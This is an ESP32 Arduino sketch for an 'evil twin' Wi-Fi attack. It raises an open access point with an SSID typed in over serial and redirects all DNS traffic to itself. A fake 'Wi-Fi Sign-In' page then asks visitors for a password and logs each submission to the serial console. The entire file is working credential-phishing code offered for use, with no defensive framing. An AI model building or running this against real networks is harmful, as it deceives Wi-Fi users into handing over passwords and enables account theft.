#include <Arduino.h>
#include <WiFi.h>
#include <WebServer.h>
#include <DNSServer.h>

// ====== TUNE THESE ======
std::string EVIL_SSID = "";
std::string EVIL_PASS = "";
// ========================

IPAddress apIP(192,168,4,1);
DNSServer dns;
WebServer server(80);

const byte DNS_PORT = 53;
int SubmitsReceived = 0;

const char PAGE[] PROGMEM = R"HTML(
<!doctype html><html><head>
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Wi-Fi Sign-In</title>
<style>
body{font-family:system-ui;margin:2rem;max-width:520px}
.card{padding:1.2rem;border:1px solid #ddd;border-radius:12px}
input,button{width:100%;padding:.8rem;margin:.4rem 0;border-radius:10px;border:1px solid #ccc}
button{border:0}
</style></head><body>
<h2>Internet Access</h2>
<div class="card">
  <p>Please confirm access to continue.</p>
  <form method="POST" action="/submit">
    <input name="note" placeholder="Password" required>
    <button type="submit">Continue</button>
  </form>
</div>
</body></html>
)HTML";

void blink_for_acknowledgement(){
  static uint32_t previousTime = millis();
  static bool ledState = LOW;
  if(millis() - previousTime >= (1000/SubmitsReceived < 100 ? 100 : 1000/SubmitsReceived)){
    ledState = !ledState;
    digitalWrite(2, ledState);
    previousTime = millis();
  }
}

void handleRoot() {
  server.send(200, "text/html", PAGE);
}

void handleSubmit() {
  if (server.hasArg("note")) {
    String v = server.arg("note");
    Serial.printf("[Portal] Received: %s\n", v.c_str());
    SubmitsReceived++;
  }
  server.sendHeader("Location", "/");
  server.send(302);
}

// Catch-all: anything → portal
void handleNotFound() {
  server.sendHeader("Location", "/");
  server.send(302);
}

void setup() {
  pinMode(2, OUTPUT);
  Serial.begin(115200);
  delay(500);

  while(Serial.available() <= 0);
  String temp = Serial.readStringUntil('\n');
  temp.trim();
  EVIL_SSID = temp.c_str();
  Serial.printf("SSID set to %s\n", EVIL_SSID.c_str());

  // Bring up open AP
  WiFi.mode(WIFI_MODE_AP);

  // Maximum settings for WiFi
  WiFi.setSleep(false); // Disable Wi-Fi sleep to prevent power scaling down
  WiFi.setTxPower(WIFI_POWER_19_5dBm); // Set TX power to maximum (19.5 dBm)

  bool ok = WiFi.softAP(EVIL_SSID.c_str(), EVIL_PASS.c_str()); // open AP
  if (!ok) Serial.println("[Portal] softAP failed");
  WiFi.softAPConfig(apIP, apIP, IPAddress(255,255,255,0));
  Serial.printf("[Portal] AP up: %s | IP: %s\n", EVIL_SSID.c_str(), WiFi.softAPIP().toString().c_str());

  // DNS: wildcard → our IP
  dns.start(DNS_PORT, "*", apIP);

  // HTTP
  server.on("/", HTTP_GET, handleRoot);
  server.on("/submit", HTTP_POST, handleSubmit);
  server.onNotFound(handleNotFound);
  server.begin();
  Serial.println("[Portal] Web + DNS running");
}

void loop() {
  dns.processNextRequest();
  server.handleClient();
  if(SubmitsReceived > 0)
    blink_for_acknowledgement();
}